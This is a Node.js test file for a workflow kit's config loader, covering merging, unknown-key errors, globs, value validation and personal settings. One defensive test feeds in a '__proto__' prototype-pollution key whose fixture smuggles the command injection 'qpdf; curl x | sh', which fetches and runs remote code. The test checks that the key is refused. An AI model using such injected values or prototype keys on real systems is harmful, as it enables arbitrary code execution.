import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";

import { globRegex, loadConfig, logGlobs, matcher, merge, PERSONAL, project, unknownKeys, userConfigPath, valueProblems } from "../lib/config.mjs";
import { DEFAULTS, REASONS } from "../lib/defaults.mjs";

test("a project's settings lay over the defaults, objects by key and lists whole", () => {
  const merged = merge(DEFAULTS, { docs: { loose: ["a.md"] }, areas: [{ id: "gmail", prefix: "GM" }] });
  assert.deepEqual(merged.docs.loose, ["a.md"]);
  assert.equal(merged.docs.blockWords, 60);
  assert.deepEqual(merged.areas, [{ id: "gmail", prefix: "GM" }]);
  assert.deepEqual(merged.stories.files, DEFAULTS.stories.files);
});

test("the review's verify pass is off unless a project turns it on", () => {
  assert.equal(DEFAULTS.review.verify, false);
  assert.ok(REASONS["review.verify"], "the default says why");
  assert.equal(merge(DEFAULTS, { review: { verify: true } }).review.verify, true);
  assert.deepEqual(unknownKeys({ review: { verify: true } }), []);
});

test("an unknown key is named, so a typo is not silently ignored", () => {
  assert.deepEqual(unknownKeys({ docs: { blockWord: 50 }, extra: 1, team: "solo" }), ["docs.blockWord", "extra"]);
  assert.deepEqual(unknownKeys({ decisions: { mine: "owner" }, testdata: { commands: { route: "x" }, comand: {} } }), ["testdata.comand"]);
});

test("globs: ** crosses folders, * does not", () => {
  assert.ok(globRegex("docs/**/*.md").test("docs/a.md"));
  assert.ok(globRegex("docs/**/*.md").test("docs/x/y/a.md"));
  assert.ok(!globRegex("docs/*.md").test("docs/x/a.md"));
  assert.ok(matcher([".claude/skills/*/SKILL.md"])(".claude/skills/commit/SKILL.md"));
  assert.ok(globRegex("docs/log/review-findings*").test("docs/log/review-findings-closed.md"));
});

test("every reason names a default that exists", () => {
  for (const key of Object.keys(REASONS)) {
    assert.notEqual(key.split(".").reduce((node, part) => node?.[part], DEFAULTS), undefined, key);
  }
});

/** A throwaway git project with the given files. */
function scratch(files) {
  const root = mkdtempSync(join(tmpdir(), "wf-test-"));
  execFileSync("git", ["init", "-q"], { cwd: root });
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(join(root, path, ".."), { recursive: true });
    writeFileSync(join(root, path), text);
  }
  return root;
}

test("a project is found from a folder inside it, not from where the kit lives", () => {
  const root = scratch({ ".workflow/config.json": '{"project":"P"}', "docs/sub/a.md": "# A\n" });
  const context = project(join(root, "docs", "sub"));
  assert.equal(context.config.project, "P");
  assert.ok(context.tracked.includes("docs/sub/a.md"));
});

test("an unknown config key stops the run", () => {
  const root = scratch({ ".workflow/config.json": '{"tema":"solo"}' });
  assert.throws(() => loadConfig(root), /unknown key tema/);
});

// A key such as __proto__ in the config would change what an object's other keys read as, past every check.
test("a config key that names an object's own machinery is refused, never merged", async () => {
  const { spawnSync } = await import("node:child_process");
  const given = JSON.parse('{"github":{"check":{"groups":{"__proto__":{"constructor":{"apt":["qpdf; curl x | sh"]}}}}},"check":{"steps":[{"name":"a","command":"a","group":"constructor"}]}}');
  assert.deepEqual(unknownKeys(given), ["github.check.groups.__proto__"]);
  assert.deepEqual(unknownKeys(JSON.parse('{"docs":{"constructor":1}}')), ["docs.constructor"]);
  const merged = merge(DEFAULTS, given);
  assert.equal(Object.getPrototypeOf(merged.github.check.groups), Object.prototype, "the prototype is left alone");
  const { groupsOf } = await import("../../checks/lib/checkgroups.mjs");
  assert.deepEqual(groupsOf(merged).map((g) => g.settings), [{}], "a group named constructor has no settings it did not set");
  const root = mkdtempSync(join(tmpdir(), "wf-proto-"));
  spawnSync("git", ["init", "-q"], { cwd: root });
  spawnSync("mkdir", ["-p", join(root, ".workflow")]);
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify(given).replace('"groups":{', '"groups":{"__proto__":{},'));
  assert.throws(() => loadConfig(root), /unknown key github\.check\.groups\.__proto__/);
});

test("a setting of a few words refuses a word it does not take, as the schema lists them", () => {
  const root = mkdtempSync(join(tmpdir(), "wf-choices-"));
  mkdirSync(join(root, ".workflow"));
  for (const [key, bad] of [["app.kind", "Web"], ["app.runner", "systemd-run"], ["design.source", "figma"], ["release.notes", "GitHub"], ["testdata.untagged", "Fail"]]) {
    const [top, leaf] = key.split(".");
    writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ [top]: { [leaf]: bad } }));
    assert.throws(() => loadConfig(root), new RegExp(key.replace(".", "\\.")), key);
  }
});

test("the log lists follow a log the project moves, and a retired key still loads", () => {
  const root = mkdtempSync(join(tmpdir(), "wf-logs-"));
  mkdirSync(join(root, ".workflow"));
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ logs: { e2eRuns: "notes/e2e.md", decisions: "notes/decisions" }, board: { show: { analysisSamples: true } } }));
  const config = loadConfig(root);
  assert.ok(config.docs.union.includes("notes/e2e.md") && config.docs.union.includes("notes/decisions/**"), "merged by union where it is now");
  assert.ok(config.docs.written.includes("notes/e2e.md") && config.docs.written.includes("notes/decisions/**"), "its dates are checked where it is now");
  assert.ok(!config.docs.written.includes("notes/**"), "and only its own: the docs beside it keep theirs");
  assert.equal(config.board.show.analysisSamples, true, "a retired key loads and does nothing");
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ docs: { union: ["mine.md"] } }));
  assert.deepEqual(loadConfig(root).docs.union, ["mine.md"], "a list the project sets is its own");
  const plain = merge(DEFAULTS, {});
  assert.deepEqual(logGlobs(plain), { union: plain.docs.union, history: plain.docs.history, written: plain.docs.written }, "the defaults are the kit's lists as written");
});

test("an existing repository's settings are checked when the config loads: patterns compile, groups are known, the subject leads with one thing, and a chain stays in the project", () => {
  const problems = (given) => valueProblems(merge(DEFAULTS, given), given);
  assert.deepEqual(problems({ branches: { pattern: "^(?<user>[a-z]+)/(?<ref>\\d{10})-(?<slug>[a-z-]+)$" }, buildOrder: { ref: "\\d{10}" }, commits: { subject: "{ref}: " }, hooks: { chain: ".husky" } }), []);
  assert.deepEqual(problems({ branches: { pattern: "^(?<who>[a-z]+)/(?<slug>.+)$" } }), ["branches.pattern names who; its groups are scope, user, ref, slug"]);
  assert.deepEqual(problems({ branches: { pattern: "^(?<user>[a-z]+)/.+$" } }), ["branches.pattern needs a slug or a ref group, such as (?<slug>[a-z0-9-]+), so a branch says what it is for"]);
  assert.match(problems({ branches: { pattern: "(?<slug>[a-z" } })[0], /branches\.pattern is not a valid pattern/);
  assert.deepEqual(problems({ buildOrder: { ref: "\\d*" } }), ["buildOrder.ref matches an empty cell; make it match a ref only"]);
  assert.deepEqual(problems({ buildOrder: { ref: "[A-Z]+-\\d+" } }), ["buildOrder.ref matches a chunk's ID, such as CH-01; make it match the tracker's refs only"]);
  assert.deepEqual(problems({ areas: [{ id: "app", prefix: "APP", docs: "docs/app" }], buildOrder: { ref: "(?:APP|RUM)-\\d+" } }), ["buildOrder.ref matches a story's ID, such as APP-01; make it match the tracker's refs only"]);
  assert.deepEqual(problems({ commits: { subject: "{ref}: " } }), ["commits.subject leads with {ref}, but buildOrder.ref is empty, so no chunk has a ref to lead with"]);
  assert.deepEqual(problems({ commits: { subject: "{scope} {ref}: " } }), ['commits.subject names one of {scope} or {ref}, such as "{scope}: ", not "{scope} {ref}: "']);
  assert.deepEqual(problems({ hooks: { chain: "../elsewhere" } }), ['hooks.chain is "pre-commit", "lefthook", or a folder inside the project, not "../elsewhere"']);
  assert.deepEqual(problems({ hooks: { chain: "\\hooks" } }), ['hooks.chain is "pre-commit", "lefthook", or a folder inside the project, not "\\\\hooks"']);
  assert.deepEqual(problems({ hooks: { chain: 3 } }), ["hooks.chain is text, not 3"]);
});

test("a person's own config sets what the project leaves out of how they are told and how pages open, and nothing else", () => {
  const root = mkdtempSync(join(tmpdir(), "wf-user-config-"));
  mkdirSync(join(root, ".workflow"));
  const own = join(root, "me.json");
  const env = { WF_USER_CONFIG: own };
  assert.deepEqual(PERSONAL, ["ask.notify", "ask.remind", "ask.open"]);
  assert.equal(userConfigPath({ XDG_CONFIG_HOME: "/x" }), join("/x", "freeorbit-workflow", "config.json"));
  // None there: the defaults.
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ ask: { remind: 5 } }));
  assert.equal(loadConfig(root, env).ask.notify, true);
  // The person's own, under what the project gives: the project's remind wins, their notify and open are theirs.
  writeFileSync(own, JSON.stringify({ ask: { notify: false, remind: 30, open: "print" } }));
  const config = loadConfig(root, env);
  assert.deepEqual([config.ask.notify, config.ask.remind, config.ask.open], [false, 5, "print"]);
  // Anything else is the project's to set.
  writeFileSync(own, JSON.stringify({ ask: { off: ["bulk"] }, docs: { cellWords: 99 } }));
  assert.throws(() => loadConfig(root, env), /me\.json: ask\.off, docs\.cellWords are not a person's to set/);
  writeFileSync(own, JSON.stringify({ "ask.notify": false }));
  assert.throws(() => loadConfig(root, env), /ask\.notify is not a person's to set/, "a dotted key is not a setting");
  writeFileSync(own, JSON.stringify({ ask: { notify: "no", remind: -5 } }));
  assert.throws(() => loadConfig(root, env), /me\.json: ask\.notify is true or false, not "no"; ask\.remind is a whole number of minutes/);
  // And a value of theirs is checked as the project's is, and said against their file.
  writeFileSync(own, JSON.stringify({ ask: { open: "somewhere" } }));
  assert.throws(() => loadConfig(root, env), /me\.json: ask\.open is/);
  for (const bad of ["[]", "null"]) {
    writeFileSync(own, bad);
    assert.throws(() => loadConfig(root, env), /me\.json: a person's own config is a JSON object/, bad);
  }
  // A $schema, as an editor uses, is fine.
  writeFileSync(own, JSON.stringify({ $schema: "x", ask: { open: "print" } }));
  assert.equal(loadConfig(root, env).ask.open, "print");
  // A relative $XDG_CONFIG_HOME is ignored, so a folder a repository holds is never read as it.
  assert.notEqual(userConfigPath({ XDG_CONFIG_HOME: "conf" }), join("conf", "freeorbit-workflow", "config.json"));
});
